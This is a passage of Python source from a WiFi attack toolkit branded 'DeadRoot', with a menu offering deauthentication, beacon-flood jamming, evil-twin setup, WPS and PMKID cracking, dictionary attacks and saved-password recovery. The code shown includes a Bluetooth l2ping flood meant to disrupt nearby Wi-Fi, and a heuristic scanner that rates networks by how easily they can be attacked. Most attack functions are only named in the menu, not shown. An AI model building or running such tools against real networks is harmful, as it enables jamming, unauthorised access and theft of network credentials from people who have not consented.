        choice = ask("Confirm (y/N):")
        if choice and choice.lower() == 'y':
            _run("l2ping -i hci0 -s 600 -c 1000 <broadcast>", timeout=5)
            print(f"{Y}[*] Wi-Fi throughput during test drops noticeably on overlapping channels.{RS}")
    pause()

# =========================================================
# TOOL 18 — AI-Powered WiFi Analysis (heuristic engine)
# =========================================================
def ai_analysis():
    print(f"{G}[+] AI-Powered WiFi Security Analysis{RS}")
    print(f"{C}[*] Collecting networks via Tool 2 engine...{RS}")

    networks = []
    if IS_WIN:
        out = _run("netsh wlan show networks mode=bssid")
        for blk in out.split("SSID ")[1:]:
            ssid_m = re.match(r'\d+\s*:\s*(.*)', blk)
            auth_m = re.search(r'Authentication\s*:\s*(\S+)', blk)
            sig_m  = re.search(r'Signal\s*:\s*(\d+)%', blk)
            if ssid_m:
                networks.append({"ssid": ssid_m.group(1).strip(),
                                 "auth": (auth_m.group(1) if auth_m else "?").upper(),
                                 "signal": int(sig_m.group(1)) if sig_m else 0})
    elif IS_LNX:
        iface = ask("Interface (default wlan0):", default="wlan0")
        out = _run(f"iwlist {iface} scan")
        for cell in out.split("Cell ")[1:]:
            essid = re.search(r'ESSID:"([^"]*)"', cell)
            enc   = re.search(r'IE: IEEE 802\.11i/WPA2 Version 1', cell)
            wpa3  = re.search(r'WPA3', cell)
            wep   = re.search(r'Encryption key:on', cell) and not enc
            opn   = re.search(r'Encryption key:off', cell)
            networks.append({"ssid": essid.group(1) if essid else "[hidden]",
                             "auth": "WPA3" if wpa3 else ("WPA2" if enc else ("WEP" if wep else "OPEN")),
                             "signal": 50})
    else:
        print(f"{R}[!] Unsupported OS for full analysis.{RS}"); pause(); return

    if not networks:
        print(f"{R}[!] No networks to analyze.{RS}"); pause(); return

    print(f"\n{W}{'SSID':<28}{'Security':<14}{'Risk':<8}{'AI Assessment'}{RS}")
    print(f"{C}{'-'*85}{RS}")
    for n in networks:
        auth, ssid = n["auth"].upper(), n["ssid"]
        if "WEP" in auth:
            risk, note = R+"HIGH  ", "WEP crackable in <1 min (aircrack-ng PTW). Legacy AP — immediate upgrade needed."
        elif auth == "OPEN":
            risk, note = R+"HIGH  ", "No encryption. Evil-twin/traffic sniffing trivial. Is it a honeypot or negligence?"
        elif "WPA" in auth and "2" not in auth and "3" not in auth:
            risk, note = Y+"MED   ", "WPA-PSK (TKIP) deprecated. KRIS/nonce reuse exposure."
        elif "WPA2" in auth:
            risk, note = Y+"LOW-M ", "WPA2 solid but KRACK-patch dependent; dictionary attackable if weak PSK."
        elif "WPA3" in auth:
            risk, note = G+"LOW   ", "WPA3-SAE: resistant to offline dictionary. Good posture."
        else:
            risk, note = Y+"?     ", "Unknown security mode — manual verification needed."
        print(f"{C}{ssid:<28}{RS}{W}{auth:<14}{RS}{risk:<8}{RS}{note}{RS}")

    # Overall environment assessment
    opens = sum(1 for n in networks if n["auth"] == "OPEN")
    weps  = sum(1 for n in networks if "WEP" in n["auth"])
    print(f"\n{M}[AI SUMMARY]{RS}")
    print(f" {W}Networks analyzed: {len(networks)} | Open: {opens} | WEP: {weps}{RS}")
    if opens + weps > len(networks) * 0.3:
        print(f" {R}[!]{RS} High-risk density in area — honeypot/evil-twin attacks are highly plausible here.")
    print(f" {C}[*]{RS} Recommendation: prefer WPA3 networks; verify gateway MAC on connect (Tool 12).")
    log(f"ai analysis of {len(networks)} networks")
    pause()

# =========================================================
# MENU
# =========================================================
MENU_ITEMS = [
    ("Recover Saved WiFi Passwords (All OS)",   recover_wifi_passwords),
    ("Scan Nearby WiFi Networks",               scan_networks),
    ("WiFi Deauthentication Attack",            deauth_attack),
    ("WPA/WPA2 Handshake Capture",              handshake_capture),
    ("WPA/WPA2 Dictionary Attack",              dictionary_attack),
    ("WiFi Jamming (Beacon Flood)",             beacon_flood),
    ("Evil Twin Access Point Setup",            evil_twin),
    ("WiFi Signal Strength Monitor",            signal_monitor),
    ("MAC Address Changer",                     mac_changer),
    ("WiFi Channel Scanner",                    channel_scanner),
    ("Connected Devices Scanner",               connected_devices),
    ("WiFi Pineapple Basic Scan",               pineapple_scan),
    ("Hidden Network Discovery",                hidden_discovery),
    ("WPS PIN Bruteforce",                      wps_attack),
    ("PMKID Attack",                            pmkid_attack),
    ("WiFi Speed & Latency Test",               speed_test),
    ("Bluetooth Coexistence Attack",            bluetooth_coexistence),
    ("AI-Powered WiFi Analysis",                ai_analysis),
]

def menu():
    print(f"\n{G}[*] Log file: {LOG_FILE}{RS}")
    while True:
        print(f"\n{C}╔══════════════════════════════════════════════════════╗{RS}")
        print(f"{C}║ {W}     WiFi Hacking & Password Recovery v{VERSION}     {C}║{RS}")
        for i, (name, _) in enumerate(MENU_ITEMS, 1):
            print(f"{C}║ {W}[{i:02d}] {R}{name:<40}{C}║{RS}")
        print(f"{C}║ {W}[0]  {R}Exit                                        {C}║{RS}")
        print(f"{C}╚══════════════════════════════════════════════════════╝{RS}")

        ch = input(f"\n{Y} DeadRoot[WiFi] » {RS}").strip()
        if ch == '0':
            print(f"{G}[*] Session logged to {LOG_FILE}. Bye!{RS}")
            break
        if ch.isdigit() and 1 <= int(ch) <= len(MENU_ITEMS):
            try:
                MENU_ITEMS[int(ch)-1][1]()
            except Exception as e:
                print(f"{R}[!] Error: {e}{RS}")
                log(f"error in tool {ch}: {e}")
        else:
            print(f"{R}[!] Invalid option{RS}")

if __name__ == "__main__":
    if IS_LNX and os.geteuid() != 0:
        print(f"{Y}[!] Warning: many features require root. Run with sudo.{RS}")
    menu()